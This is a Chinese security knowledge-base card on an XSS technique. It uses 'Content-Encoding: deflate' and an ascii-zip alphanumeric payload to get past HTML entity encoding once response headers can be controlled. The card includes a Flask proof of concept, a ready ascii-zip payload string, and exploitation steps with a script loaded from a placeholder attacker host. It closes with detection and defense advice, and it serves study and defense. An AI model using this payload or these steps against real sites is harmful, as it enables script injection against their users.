---
id: web-generic-xss-content-encoding-deflate-ascii-zip-html-entity-bypass
title: 'Content-Encoding: deflate 让浏览器自动解压绕过 HTML 实体编码：ascii-zip 生成纯 [A-Za-z0-9] 压缩串，被控响应头改 text/html 后解出 <script> XSS'
type: scenario
domain: web
path: web/generic/xss
technique: content-encoding-deflate-ascii-zip-html-entity-bypass
tags:
- web
- xss
- content-encoding
- deflate
- ascii-zip
- html-entity
- browser-decoding
- cache-poisoning
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1334
  verified_at: '2026-12-16T21:51:10+08:00'
  notes: 已对照原文全文与图片核对：Content-Encoding deflate 让浏览器自动解压、Flask 验证 PoC、ascii-zip 字符串与题意均与原文一致；修正 aliases 中 YAML 未加引号导致被解析为映射的条目（加引号后为字符串）；原文无受影响版本与 CVE。
url: /docs/web/generic/xss/web-generic-xss-content-encoding-deflate-ascii-zip-html-entity-bypass/
draft: false
kb_aliases:
- ascii-zip XSS
- Content-Encoding 绕过 HTML 实体编码
- deflate XSS
- 'Content-Encoding: deflate 自动解压'
- 浏览器解码绕过实体转义
- ascii-zip
---

## 一句话结论

输出点把用户内容做 HTML 实体编码（`<`、`>`、引号被转义）时，直接注入 `<script>` 会被转成文本；但只要响应头可控（如经缓存投毒/响应头注入改写），声明 `Content-Encoding: deflate` + `Content-Type: text/html`，浏览器就会在渲染前自动解压正文：用 ascii-zip 把 `<script>...</script>` 压成仅含 `[A-Za-z0-9]` 的 deflate 流（HTML 实体编码不会改动这些字符），浏览器解压后得到可执行的 HTML/JS，实现 XSS。

## 原理

- **浏览器先解压再解析 HTML**：`Content-Encoding` 告诉客户端消息体做了何种编码转换；浏览器收到 deflate 内容会自动解压，再把得到的字节当 document 解析。HTML 实体编码只作用在原始文本的 `<`、`>`、`&`、引号等字符上，不会改动压缩后的字节本身——于是“先压缩、浏览器后解压”绕开了实体转义。
- **为什么用 ascii-zip**：普通 zlib/deflate 压缩输出含大量非 ASCII 和标点字节，放进被 HTML 实体编码的内容会被改写而无法解压；ascii-zip 是“输出字节始终在 `[A-Za-z0-9]` 范围内”的 deflate 压缩器，字母数字不会被实体编码改动，压缩流可以原样存活在转义过的文本里。
- **还需要控制响应头**：后端默认 `Content-Type: text/plain`（实体转义后的内容）时浏览器不会当 HTML 渲染，也不一定按 deflate 解码；原文通过缓存投毒把 `Content-Encoding: deflate` 与 `Content-Type: text/html;` 作为伪造响应头写给浏览器（见关联卡）。
- **原文验证**：用 Flask 设 `resp.headers['Content-Encoding'] = 'deflate'` 并 `set_data(zlib.compress(b'<script>alert(1)</script>'))`，curl 看到乱码，浏览器自动解压后弹出 `alert(1)`；正式利用改用 ascii-zip 串，把响应头塞进可控正文开头（缓存投毒），浏览器解码后渲染出 `<script src=...>`。
- 成立前提：HTML 实体编码/转义是输出侧唯一障碍（没有在解码后再过滤）；攻击者能影响响应的 `Content-Encoding` 与 `Content-Type` 头。

## 触发条件

- 输出点对内容做 HTML 实体编码，但攻击者仍能（部分）控制响应体字节；
- 攻击者可控制/影响响应头（缓存投毒、响应头注入、可控头等），能把 `Content-Encoding` 设为 deflate、`Content-Type` 设为 text/html；
- 浏览器支持并自动解码 deflate（常见浏览器均支持）；
- 有 ascii-zip 之类能把压缩输出限制在字母数字集的编码器，使压缩流穿过实体编码。

## 利用步骤

1. 准备要执行的 HTML/JS（如 `<script src="//<attacker>/x.js"></script>`）。
2. 用 ascii-zip 压缩，得到仅含 `[A-Za-z0-9]` 的 deflate 流（原文示例串见 PoC）。
3. 把压缩流放进可控响应体（如某条 quote 的正文最后一段），同时让同一响应最前面带上伪造头 `Content-Encoding: deflate\r\nContent-Type: text/html;\r\n`（原文经 HTTP/0.9 缓存投毒实现，见关联卡）。
4. 受害者浏览器拿到响应后自动 deflate 解压，按 HTML 解析执行 `<script>`。

## PoC

```python
# 原理验证：只要响应头声明 Content-Encoding: deflate，浏览器就会自动解压并执行
from flask import Flask, make_response
import zlib

app = Flask(__name__)

@app.route('/')
def hello_world():
    resp = make_response()
    resp.headers['Content-Encoding'] = 'deflate'
    resp.set_data(zlib.compress(b'<script>alert(1)</script>'))
    resp.headers['Content-Length'] = resp.content_length
    return resp
```

```
# 正式载荷：ascii-zip 压缩串（只含 [A-Za-z0-9]，可穿过 HTML 实体编码）
wow = 'D0Up0IZUnnnnnnnnnnnnnnnnnnnUU5nnnnnn3SUUnUUUwCiudIbEAtwwwEtswGpDttpDDwt3ww03sG333333swwG03333sDDdFPiOMwSgoZOwMYzcoogqffVAaFVvaFvQFVaAfgkuSmVvNnFsOzyifOMwSgoy4'
# 与伪造响应头一起作为正文：Content-Encoding: deflate / Content-Type: text/html;
# 浏览器解压后得到 HTML（含 <script src=...>）
```

## 变体与关联

- 头控制来源：[[web-generic-cache-poisoning-http09-body-only-fake-response-headers]]（HTTP/0.9 只回响应体 → 伪造响应头进缓存）。
- 变体：`Content-Encoding: gzip`/`br` 同理，只要压缩输出可被构造成合法字符集（如支持字符集的压缩器或选择合适载荷）；也可用其它“客户端自动解码再解析”的通道（`Content-Type` charset、UTF-7 等）。
- 关联：[[web-generic-http-smuggling-content-encoding-request-body-waf-bypass]]、[[web-generic-file-upload-content-encoding-deflate-firewall-bypass]]（同为端点/防护对 Content-Encoding 处理不一致的思路，非同链）。

## 检测与防御

- 检测：响应的 `Content-Encoding: deflate` 与 `Content-Type: text/html` 来自攻击者可控内容；缓存响应头里出现重复状态行/异常头；正文是高熵字母数字串且可 inflate 为 HTML/JS。
- 防御：修复响应头注入/缓存投毒（根因）；对不可信输出强制 `Content-Type: text/plain`（或 `application/octet-stream`）+ `X-Content-Type-Options: nosniff`；输出侧实体编码 + CSP 禁止内联/外联脚本；缓存层校验响应头结构。
